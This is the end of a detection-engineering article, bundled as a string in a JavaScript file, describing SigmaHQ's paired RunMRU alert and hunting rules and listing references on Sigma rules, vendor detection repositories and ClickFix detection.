> [!FIELD] SigmaHQ, 2024
> SigmaHQ's \`RunMRU\` rules by Ahmed Farouk and Nasreddine Bencherchali come as a pair. The \`high\` [rule in \`rules/\`](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_runmru_susp_command_execution.yml) needs PowerShell plus a suspicious keyword, and the \`low\` [rule in \`rules-threat-hunting/\`](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/registry/registry_set/registry_set_runmru_command_execution.yml) keeps every entry for hunters. When a rule matches too much, split it into an alert and a hunt.

## References

- [SigmaHQ rule repository](https://github.com/SigmaHQ/sigma)
- [SigmaHQ release packages (Releases.md)](https://github.com/SigmaHQ/sigma/blob/master/Releases.md)
- [SigmaHQ release workflow](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/release.yml)
- [Packaging script: tests/sigma-package-release.py](https://github.com/SigmaHQ/sigma/blob/master/tests/sigma-package-release.py)
- [Introducing Sigma rule packages and releases](https://medium.com/sigma-hq/introducing-sigma-rule-packages-releases-76043ce42e81)
- [Sigma rules specification: status and level](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md)
- [Sigma filters specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-filters-specification.md)
- [Sigma correlation rules specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [pySigma processing conditions](https://github.com/SigmaHQ/pySigma/blob/main/sigma/processing/conditions/rule.py)
- [SigmaHQ: Psexec Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_sysinternals_psexec_execution.yml)
- [CISA AA23-193A: Enhanced monitoring to detect APT activity targeting Outlook Online](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-193a)
- [Hayabusa rules](https://github.com/Yamato-Security/hayabusa-rules)
- [Chainsaw](https://github.com/WithSecureLabs/chainsaw)
- [The DFIR Report: Sigma rules](https://github.com/The-DFIR-Report/Sigma-Rules)
- [mdecrevoisier/SIGMA-detection-rules](https://github.com/mdecrevoisier/SIGMA-detection-rules)
- [detections.ai: About](https://detections.ai/about)
- [detections.ai: Plans](https://detections.ai/pricing)
- [mikecybersec: Detecting ClickFixing with detections.ai](https://mikecybersec.medium.com/detecting-clickfixing-with-detections-ai-community-sourced-detections-ecc774adabf9)
- [SOC Prime: Community subscription](https://help.socprime.com/en/articles/6258420-community)
- [Uncoder IO](https://github.com/UncoderIO/Uncoder_IO)
- [Elastic detection-rules](https://github.com/elastic/detection-rules)
- [Elastic License 2.0 (detection-rules)](https://github.com/elastic/detection-rules/blob/main/LICENSE.txt)
- [Splunk security_content](https://github.com/splunk/security_content)
- [Azure-Sentinel](https://github.com/Azure/Azure-Sentinel)
- [Microsoft-365-Defender-Hunting-Queries (deprecated)](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries)
- [Detection Rule License 1.1](https://github.com/SigmaHQ/Detection-Rule-License)
- [SigmaHQ yamllint configuration](https://github.com/SigmaHQ/sigma/blob/master/.yamllint)
- [yamllint: key-duplicates](https://yamllint.readthedocs.io/en/stable/rules.html#module-yamllint.rules.key_duplicates)
- [Azure-Sentinel: CertUtil Used for File Download](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/Certutil-Download-Abuse.yaml)
- [SigmaHQ: Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml)
- [Microsoft: Think before you ClickFix](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/)
- [Azure-Sentinel: ClickFix and FileFix execution correlated with RunMRU](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml)
- [SigmaHQ: Potential ClickFix Execution Pattern - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml)
- [SigmaHQ: Command Executed Via Run Dialog Box - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/registry/registry_set/registry_set_runmru_command_execution.yml)
- [SigmaHQ: Potentially Suspicious Command Executed Via Run Dialog Box](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_runmru_susp_command_execution.yml)
- [Nextron Systems: How to Write Sigma Rules](https://www.nextron-systems.com/2018/02/10/write-sigma-rules/)
- [SigmaHQ: known false positives on baseline logs](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/known-FPs.csv)
`;export{e as default};
//# sourceMappingURL=packs-BSzEryge.js.map